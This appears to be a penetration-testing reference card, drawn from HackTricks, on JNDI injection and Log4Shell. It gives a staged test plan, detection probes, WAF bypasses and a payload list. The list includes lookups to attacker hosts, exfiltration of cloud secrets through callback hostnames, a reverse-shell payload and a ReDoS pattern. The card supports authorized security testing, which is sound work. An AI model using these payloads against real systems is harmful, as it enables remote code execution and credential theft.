# JNDI Injection & Log4Shell

`pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/deserialization/jndi-java-naming-and-directory-interface-and-log4shell.md)

> Attacker-controlled JNDI lookups (classically via Log4j ${jndi:...} string substitution) point a Java app at a malicious LDAP/RMI/DNS server, which on vulnerable JDK/Log4j combos leads to remote class loading, deserialization, and RCE.

## Fire when you see (fingerprints)
- Java backend (servlet/Spring/Tomcat, .jar/.war, Java stack traces)
- log4j-core JAR present (find / -name 'log4j-core*.jar'), versions 2.0-beta9 to 2.14.1 for CVE-2021-44228
- User-controlled data reaching logged fields: HTTP headers (User-Agent, X-Api-Version, X-Forwarded-For, Referer), form fields, JSON body (e.g. Graylog POST /api/system/sessions username)
- Outbound DNS/LDAP callback fired after injecting ${jndi:ldap://...}
- Apps that call ctx.lookup() on attacker-influenced name; LDAP URLs like ldap://host/x, rmi://host/x, iiop://host/x
- Graylog: non-GET API needs X-Requested-By header
- Apache Commons Text StringSubstitutor (interpolation independent of Log4j)


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* classify the runtime BEFORE any payload — confirm a Java backend AND `log4j-core` 2.0-beta9..2.14.1 (or Apache Commons Text `StringSubstitutor`) via Java stack traces, a version banner, or `find / -name 'log4j-core*.jar'` where source/shell exists · *expect:* a vulnerable log4j range or a StringSubstitutor sink · *→* pass: P0.2 · fail: not a Log4Shell target, stop. A JAR name or a local listener alone proves nothing about JDK defaults (Notes).
- [P0.2] controlled account; proxy + OOB listener (interactsh / Collaborator / canarytoken) armed; baseline a clean request to each candidate logged field.

**P1 · Surface mapping**
- [P1.1] enumerate user data reaching a logged sink: headers (`User-Agent`, `X-Api-Version`, `X-Forwarded-For`, `Referer`), form fields, JSON body (e.g. login `username`), search terms. One line per field.
- [P1.2] note framework quirks: Graylog non-GET needs `X-Requested-By`; apps that call `ctx.lookup()` on an attacker-influenced name (`ldap://`, `rmi://`, `iiop://`).

**P2 · Detection probes**
- [P2.1] *do:* inject `${jndi:ldap://<unique>.<oob>}` into each field (one unique sub per field) · *expect:* a DNS/LDAP callback · *→* pass: P3 · fail: no hit ⇒ try Bypasses (P2.3) / alternate transport, then next field.
- [P2.2] *do:* embed env/sysprops in the host — `${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.<oob>/a}` · *expect:* the callback subdomain carries `java.version`+`hostName` · *→* confirms the lookup AND fingerprints the JDK for the P4 reachability decision.
- [P2.3] *do:* if plain is WAF-blocked, retry obfuscated — `${${lower:j}ndi:...}`, `${${::-j}${::-n}${::-d}${::-i}:...}`, dotless-`ı` (see Bypasses), or `rmi://`/`dns://` transport · *expect:* callback fires · *→* pass: P3.
- [P2.4] *do:* where source/shell exists, run the local version scan (the `find ... | grep` in Detection) · *expect:* a jar in the vulnerable range · *→* corroborates P0.1.

**P3 · Confirmation**
- [P3.1] *do:* baseline clean header vs `${jndi:ldap://<field-unique-sub>.<oob>}`, one unique canary per field · *expect:* the OOB server logs the EXACT unique subdomain · *→* pins the precise injection point. pass: P4. Floor reminder: a callback proves the lookup ran, NOT reconstruction/exec.

**P4 · Exploitation ladder (bounded by JDK defaults)**
- [P4.1] *do:* env/secret exfil via the lookup — `${jndi:ldap://${env:AWS_SECRET_ACCESS_KEY}.<oob>}` / `${sys:user.dir}` (see Payloads) · *expect:* the value arrives in the OOB hostname · *→* pass: P4.2. Floor: exfil ONE secret as proof, redact it, stop. On a hardened JDK this is frequently the honest ceiling.
- [P4.2] *do:* exception/`%replace` exfil for values that break the DNS-label charset — `${java:${env:FLAG}}`, or a bounded binary-search `%replace` (see Payloads) · *expect:* value leaked via error/label · *→* pass: P4.3. Floor: controlled env var, LOW volume, stop at first-char proof — the `%replace`/ReDoS path is a signal channel, never run at scale, never degrade availability.
- [P4.3] *do:* (GATED on the P2.2 runtime class) RCE only where an object path is enabled — LDAP referral to marshalsec/JNDI-Exploit-Kit serving `Exploit.class` (`trustURLCodebase`), OR the serialized-object route (`trustSerialData=true` + a classpath gadget e.g. CC5), OR a local `ObjectFactory` reference · *expect:* benign command / callback as the service account · *→* RCE. Floor: operator-fires; benign command; one proof. On modern defaults (useCodebaseOnly / trustURLCodebase=false / trustSerialData=false) this is UNREACHABLE — do not claim RCE; ceiling stays at exfil.

**P5 · Escalation & chaining**
- [P5.1] a recovered app credential is privesc ONLY if a separate higher-priv account accepts it (Notes) — otherwise it is not an escalation; test on a controlled account.
- [P5.2] serialized-object route → weaponize with the CommonsCollections gadget (sibling `java-transformers` card / Related `basic-java-deserialization`); pivot: `trustSerialData=true` + CC on classpath.
- [P5.3] `StringSubstitutor` is a Log4j-independent interpolation sink with the same `${}` grammar — reference Related `commons-text-string-interpolation`; pivot: user input flows into `StringSubstitutor.replace`.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture: baseline-vs-injected per field, the OOB log with the unique subdomain (the one changed variable), the exfil'd value (redacted), the JDK+log4j version and WHY RCE was/was not reachable, raw req/resp, screenshot/HAR. Run 8-gate. Severity honest: **lookup-only** (outbound-interaction / SSRF-ish), **env-secret exfil**, or **RCE** — demonstrated ceiling only; never score a callback as RCE.

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control with the version classification (e.g. "callback fired, `trustURLCodebase=false` ⇒ RCE blocked, ceiling = env exfil") + evidence ref to this card's results and engagement memory. Refutations first-class — a patched 2.17+ / hardened-JDK result retires the RCE hypothesis for the target.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a clean-context validator replays a clean field vs `${jndi:ldap://<field-unique-sub>.<oob>}` (one unique canary per logged field) and the operator's OOB server logs the EXACT unique subdomain — proves the lookup fired and pins the injection point. Blind is still confirmed by the callback. A callback proves the lookup RAN, NOT that object reconstruction or command execution followed — RCE is a separate, JDK-gated rung.
- **Success shapes:** lookup = the DNS/LDAP callback carrying the unique sub (and, with `${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.<oob>/a}`, the env/sysprop baked into the hostname = confirm + JDK fingerprint); WAF-obfuscated variants that still fire (`${${lower:j}ndi:…}`, `${${::-j}${::-n}${::-d}${::-i}:…}`, dotless-`ı`, `rmi://`/`dns://` transports, `127.0.0.1#evil` 2.15 bypass) are confirms, not negatives; EXFIL = a secret in the callback label (`${env:AWS_SECRET_ACCESS_KEY}` / `${sys:user.dir}`), or an exception/`%replace` channel (`${java:${env:FLAG}}`, bounded binary-search) for charset-breaking values; RCE (GATED on the P2.2 runtime) = remote-factory `.class` (marshalsec / JNDI-Exploit-Kit, `trustURLCodebase`), serialized-object (`trustSerialData=true` + a classpath gadget e.g. CC5), or a local `ObjectFactory` reference → benign command / OOB as the service account. On modern defaults (`useCodebaseOnly` / `trustURLCodebase=false` / `trustSerialData=false` / JDK24 removed / JDK17 factory filters) the RCE rung is `unreached`.
- **Benign proof (floor):** a unique OOB token per field for the lookup; exfil ONE controlled env var as proof, redact it, stop — the `%replace`/ReDoS path is a signal channel, LOW-volume, never run at scale (no availability impact); the gated RCE rung is operator-fired, benign command, single proof.
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — RCE where an object-reconstruction path is enabled and a benign command/OOB landed as the service account; **env/secret exfil** via the lookup is High-to-Critical by what the secret unlocks; **lookup-only** (callback fired, hardened JDK, no exec) is an outbound-interaction / SSRF-ish result (band from reach, exec `unreached`). Never score a callback as RCE.
- **Fallback:** clean deterministic oracle (unique-subdomain OOB callback + env-value-in-hostname exfil + per-OS command output for the gated RCE rung).

**Dedup:** collapse-by-root-cause · key = the vulnerable interpolation/lookup COMPONENT per host (the `log4j-core` instance, or a distinct `StringSubstitutor` / `ctx.lookup` sink) — every logged field reaching the SAME component collapses to one finding + a vector count (one upgrade fixes all); a genuinely distinct sink component is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Inject OOB payload into every reflected/logged field and watch for DNS/LDAP hit: ${jndi:ldap://x.burpcollaborator.net}, canarytokens, interactsh, dnslog.cn, log4shell.huntress.com
- Embed env/sysprops into the callback hostname to confirm AND exfil: ${jndi:ldap://jv-${sys:java.version}-hn-${hostName}.oob/a}
- Local version scan: find / -name 'log4j-core*.jar' | grep -E 'log4j-core-(1\.[^0]|2\.[0-9][^0-9]|2\.1[0-6])'
- Automated scanners: log4j-scan (fullhunt), Log4j-RCE-Scanner, silentsignal burp-log4shell, cisagov/log4j-scanner, Qualys log4jscanwin, logpresso scanner, palantir/log4j-sniffer
- A received DNS/LDAP callback proves the lookup ran, NOT that object reconstruction or command execution followed — must still exploit


## Exploitation
- Remote factory class via LDAP/RMI referral: marshalsec LDAPRefServer redirects to HTTP server hosting Exploit.class with code in static{} block; payload ${jndi:ldap://IP:1389/Exploit}
- JNDIExploit / JNDI-Exploit-Kit / JNDI-Injection-Exploit-Plus: auto-serve exploits — ldap://host:1389/Basic/Command/Base64/<b64cmd>, /Basic/ReverseShell/<ip>/<port>, /Basic/Dnslog/<domain>
- LDAP serialized-object route: javaSerializedData reconstructed if com.sun.jndi.ldap.object.trustSerialData=true + compatible local gadget on classpath
- ysoserial / ysoserial-modified generate gadget .ser (e.g. CommonsCollections5) served via JNDI-Exploit-Kit -P /tmp/cc5.ser for apps that only trust classpath gadget classes
- Local ObjectFactory reference: a factory class already on classpath selected via JNDI Reference (subject to factory filters)
- Post-Log4Shell (2.15+): message lookups removed, JNDI disabled by default; only exploitable where recursive config lookups are enabled (e.g. ${sys:cmd} in PatternLayout)


## Escalation
- Lookup-only (DNS callback) -> env/secret exfiltration via ${env:AWS_SECRET_ACCESS_KEY}, ${env:AWS_SESSION_TOKEN}, ${env:HOSTNAME}, ${sys:user.dir} etc. in callback hostname
- Exfil via exceptions: ${java:${env:FLAG}} forces unknown-lookup exception printed to stdout/stderr revealing value
- Blind char-by-char exfil via %replace conversion pattern: regex-match triggers exception (binary search) or ReDoS/amplification timeout (time-based) e.g. %replace{${env:FLAG}}{^CTF.*}{${error}}
- Lookup -> full RCE only after reaching an enabled object-reconstruction path + matching gadget on vulnerable JDK
- Recovered app credential becomes privilege escalation only if a higher-priv account separately accepts it


## Bypasses
- 2.15 localhost check bypass: ${jndi:ldap://127.0.0.1#evil.com/a}
- WAF obfuscation: ${${lower:j}ndi:...}, ${${upper:j}ndi:...}, ${${::-j}${::-n}${::-d}${::-i}:...}, ${${env:FOO:-j}ndi...}, unicode dotless-i ${lower:${upper:ı}}
- Alternate transports to dodge ldap filters: ${jndi:rmi://host/}, ${jndi:dns://host/}
- Graylog CSRF: must send X-Requested-By header (e.g. 'cli') or request never reaches vulnerable path


## Payloads
```
${jndi:ldap://attacker/a}
${jndi:ldap://127.0.0.1#attacker.com/a}
${${lower:j}ndi:${lower:l}${lower:d}a${lower:p}://attacker/}
${jndi:rmi://attacker/}
${jndi:ldap://IP:1389/Basic/Command/Base64/dG91Y2ggL3RtcC9wd25lZAo=}
${jndi:ldap://IP:1389/Basic/ReverseShell/IP/4444}
curl 127.0.0.1:8080 -H 'X-Api-Version: ${jndi:ldap://IP:1389/Exploit}'
${java:${env:FLAG}}
%replace{${env:FLAG}}{^(?=CTF)((.*)*)*salt$}{asd}
```


## Tools
- marshalsec (LDAPRefServer)
- JNDIExploit (feihong-cs, archived)
- JNDI-Exploit-Kit (pimps)
- JNDI-Injection-Exploit-Plus (cckuailong)
- ysoserial / ysoserial-modified
- log4j-scan, Log4j-RCE-Scanner, silentsignal burp-log4shell, cisagov/log4j-scanner, Qualys log4jscanwin, logpresso scanner, palantir/log4j-sniffer, local-log4j-vuln-scanner
- canarytokens, interactsh, dnslog.cn, Burp Collaborator, log4shell.huntress.com
- jcmd (VM.version, VM.system_properties) for runtime JVM inspection


## Notes
- CVE-2021-44228 (Critical RCE, 2.0-beta9..2.14.1); CVE-2021-45046 (incomplete 2.15 fix, DoS/bypass); CVE-2021-45105 (2.16 DoS); CVE-2021-44832 (2.17 JDBCAppender, needs config control); CVE-2021-4104 (log4j 1.x JMSAppender); CVE-2021-42550 (Logback)
- Modern JDK hardening: RMI useCodebaseOnly=true default since 7u21; LDAP trustURLCodebase=false default since 6u141/7u131/8u121; trustSerialData=false default in JDK21 / 8u461; JDK24 removed remote-code-download switches entirely; JDK17 added provider-specific factory filters
- Classify the target runtime BEFORE choosing a payload — a JAR filename or a local listener alone proves nothing about defaults
- 2.16+ removes message lookups and disables JNDI by default; config lookups still work and only expand recursively in config


## Diagrams to review (not in text)
- `../../images/image (275).png` — LDAP deserialization exploit flow screenshot — look for how a serialized Java object in the LDAP response is reconstructed; text restates it only partially
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (275).png
- `../../images/image (1059).png` — JNDI Reference (JavaFactory) exploit screenshot — look for the LDAP entry attributes (javaClassName/javaFactory/javaCodeBase) used to serve the factory class
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (1059).png


## Related
- basic-java-deserialization-objectinputstream-readobject.md
- commons-text-string-interpolation.md
- regular-expression-denial-of-service-redos.md
